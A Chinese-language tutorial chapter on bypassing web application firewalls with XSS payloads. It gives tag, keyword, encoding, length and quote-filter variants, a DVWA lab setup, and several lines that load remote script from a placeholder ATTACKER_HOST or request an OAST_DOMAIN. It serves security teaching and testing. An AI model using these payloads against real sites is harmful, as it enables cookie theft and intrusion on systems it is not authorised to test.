WAF 绕过
========================================

本节导学
----------------------------------------
- 学完能做到：拿到一处已确认存在的注入点，被 WAF 拦住时，按"标签、关键字、编码、长度、特殊字符"五个维度逐层变形，直到 payload 落地。
- 前置知识：HTML 属性与事件（见 ``xss/payload``）、URL 与 HTML 的编码层级（见 ``xss/classify``）。
- 在真实工作中的位置：与 WAF 的对抗是日常。能不能把"被拦"变成"放行"，决定一个高危点会不会被写成"已防护"。

原理
----------------------------------------
WAF 检查的是请求里的字节串，浏览器解析的是解码多次之后的语法树。两者对同一段字节的理解不一致，不一致的地方就是绕过空间。

类比：安检机拿一张形状对照表比对你的行李。你把刀拆成三段分开放，每段都不像刀，机器放行，到地方组装起来还是刀。

因果链：

1. 请求先过 WAF，规则集用正则匹配危险字面量，命中即拦。
2. 请求到达应用，应用可能再做 URL 解码、HTML 实体解码、大小写归一。
3. 浏览器按自己的规则构建 DOM，事件属性、伪协议、编码在此时生效。
4. 只要第一步的字节串里没有规则认的字面量，而第四步仍构成可执行语法，就绕过了。

一句话判据：拦截看字面量，执行看语义。变形只动字面量，不动语义。

分类与判断
----------------------------------------
按被拦的东西分五类，判据是"响应里 payload 变成了什么"：

- 标签被拦：``<script>``、``<img>`` 被整体拒绝。判据是 403 或整页空白。
- 关键字被拦：``alert``、``onerror``、``javascript`` 被删或替换成 ``***``。判据是响应里出现脱敏痕迹。
- 编码层被拦：带 ``%`` 或反斜杠的内容直接拒收。判据是纯字母内容放行而编码内容异常。
- 长度被拦：payload 过长被截断或拒收。判据是阈值附近行为突变。
- 特殊字符被拦：引号、点号、反引号被过滤。判据是提交值里出现转义后的实体。

先分类再变形。判错类别会白试十几条 payload，读一遍响应差异能省一半工作。

前置知识速查
----------------------------------------
可承载 ``javascript:`` 的属性，用来避开 ``<script>``：

::

    <a href="javascript:alert(1)">x</a>
    <img dynsrc="javascript:alert(1)">
    <img lowsrc="javascript:alert(1)">
    <bgsound src="javascript:alert(1)">
    <table background="javascript:alert(1)">
    <form action="javascript:alert(1)"><input type=submit>
    <input value=x onfocus=alert(1) autofocus>

JS 里等价于 ``alert`` 的写法，用来避开关键字匹配：

::

    window["al"+"ert"](1)
    window["\x61\x6c\x65\x72\x74"](1)       // 十六进制
    self["alert"](1) / top["al"+"ert"](1)
    [].constructor.constructor("alert(1)")()

环境准备
----------------------------------------
搭一个带过滤的靶场，把规则握在自己手里才能做对照：

::

    docker run -d --name waf-lab -p PORT:80 vulnerables/web-dvwa
    # DVWA 的中、高难度本身就是黑名单，切难度等于切规则

分步实操
----------------------------------------
Step 1：先确认是拦还是过滤
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：提交一条带唯一标记的普通内容和一条明显恶意的内容，对比两次响应。

::

    ?q=zzq123                     → 正常返回，页面含 zzq123
    ?q=<script>alert(1)</script>  → 403 / 空页 / 含 [removed] / 含 &lt;script&gt;

怎么判读：403 或空页说明请求被整体拒绝，按"标签被拦"处理；出现脱敏痕迹说明是字符串替换，按"关键字被拦"处理；原样出现说明没有 WAF，问题回到过滤逻辑本身。

Step 2：标签变形
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：``<script>`` 被拦时不必硬碰，换事件型标签与拼接写法。

::

    <scr<script>ipt>alert(1)</scr</script>ipt>
    <sCrIpT>alert(1)</sCrIpT>
    <svg/onload=alert(1)>
    <svg onload=alert(1)//
    <details open ontoggle=alert(1)>
    <marquee onstart=alert(1)>

应看到：任一形态弹窗。判读时看响应里被删的是标签名还是整个标签：只删 ``script`` 时用 ``svg``、``details`` 替代；连 ``<`` 都删时进入 Step 5 走短 payload 路线。

Step 3：关键字拆分
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：``alert`` 被拦时，把字符串放到运行时再拼起来。

::

    <svg/onload=window["al"+"ert"](1)>
    <svg/onload=window["\x61\x6c\x65\x72\x74"](1)>
    <svg/onload=self["ale"+"rt"](document.domain)>

应看到：弹窗，且响应里找不到连续的 ``alert`` 字面量。标签内部也允许回车拆分，规则通常按单行匹配：

::

    <img
    src=x
    onerror=alert(1)>

Step 4：编码层
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：规则匹配解码前的原文时，换一种编码提交。

::

    # URL 单层编码（应用自动解码一次）
    %3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E
    # 双重编码，应对 WAF 与应用解码次数不一致
    %253Cimg%2520src%253Dx%2520onerror%253Dalert(1)%253E
    # HTML 实体
    &lt;img src=x onerror=&#97;lert(1)&gt;
    # UTF-7，页面声明 charset=utf-7 时生效
    +ADw-script+AD4-alert('XSS')+ADsAPA-/script+AD4-
    # base64 与 jsfuck，用于字符受限场景
    <svg/onload=eval(atob('YWxlcnQoMSk='))>

应看到：解码后仍构成可执行语法。判读时先确认应用解码几次：一次就够时用单层；双层容易把 payload 变成纯文本。

Step 5：长度限制
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：输入框或参数只允许几十个字符时，把主体放到别处，页面上只留一句取用指令。

::

    eval(name)                          # payload 放在 window.name
    eval(location.hash.slice(1))        # payload 放在 hash
    <script src=//ATTACKER_HOST/x.js></script>
    $.getScript('//ATTACKER_HOST/x.js')  # 页面有 jQuery 时

应看到：短 payload 执行后从外部位置取回真正的代码并运行。判读时先在控制台手动设置 ``window.name`` 再触发，确认取用路径成立。

Step 6：引号与点号
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：引号被过滤时用反引号，点号被过滤时换方括号取值。

::

    <svg/onload=alert`1`>
    <svg/onload=window[`al`+`ert`](1)>
    <svg/onload=document['cookie']>

应看到：模板字符串写法弹窗；方括号写法能取到会话值。全角点（``。``）只在部分规则下不被识别为属性访问符，别当通用解。

Step 7：CSS 通道
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：脚本关键字被彻底封死时，用样式解析制造请求与数据外带。

::

    <style>@import 'http://OAST_DOMAIN/x.css';</style>
    <div style="background:url(javascript:alert(1))">x</div>

应看到：OAST_DOMAIN 收到请求。``expression()`` 与样式内的 ``javascript:`` 已被现代浏览器禁用，这一条主要用来确认"CSS 通道可用"，进一步利用见 ``xss/trick/cssi``。

验证与判读
----------------------------------------
成功判据三条：payload 在响应里以浏览器可解析的形态存在（不是被转义成的文本）；浏览器确实执行（弹窗或带外收到请求）；重复提交结果稳定。

失败时先查三件事：拦的是哪一层（对比提交值与响应值，看被删被改的位置）；应用是否二次解码（换单层编码能过，说明 WAF 与应用的解码次数不同）；浏览器是否还认这种语法（``expression()``、``<isindex>`` 一类早已失效）。

常见坑
----------------------------------------
- 用旧 payload 清单硬套。浏览器与规则集都在更新，先做 Step 1 的差异对比再选形态。
- 以为 403 就是"没有漏洞"。403 只说明规则命中，换形态可能就过。
- 双重编码当万能钥匙。应用只解码一次时，双重编码会让 payload 变成纯文本。
- 忽略 Content-Type。返回 ``text/plain`` 时浏览器不解析 HTML，payload 再对也不执行。
- 只在地址栏测。地址栏会自动编码，很多变形必须在代理里改原始请求才成立。

练习
----------------------------------------
1. 在 DVWA 中难度下，用标签、关键字、编码三种不同维度各绕一次 ``<script>`` 过滤。
2. 写一条不含 ``alert``、不含 ``<script>``、不含引号的可执行 payload，并说明每处变形对应哪条规则。
3. 给一个只允许 30 个字符的注入点，设计"短 payload + 外部脚本"的方案。
4. 综合题：目标过滤 ``<``、``>``、``alert``、引号，响应头为 ``text/html``。设计一条可执行链，并说明为什么它不依赖标签。

小结
----------------------------------------
WAF 匹配字面量，浏览器解析语义；判类看响应差异，变形只在五个维度里选，不动语义。

参考链接
----------------------------------------
- `OWASP: XSS Filter Evasion Cheat Sheet <https://cheatsheetseries.owasp.org/cheatsheets/XSS_Filter_Evasion_Cheat_Sheet.html>`_
- `HTML5 Security Cheatsheet <https://html5sec.org/>`_
- `PortSwigger: XSS contexts <https://portswigger.net/web-security/cross-site-scripting/contexts>`_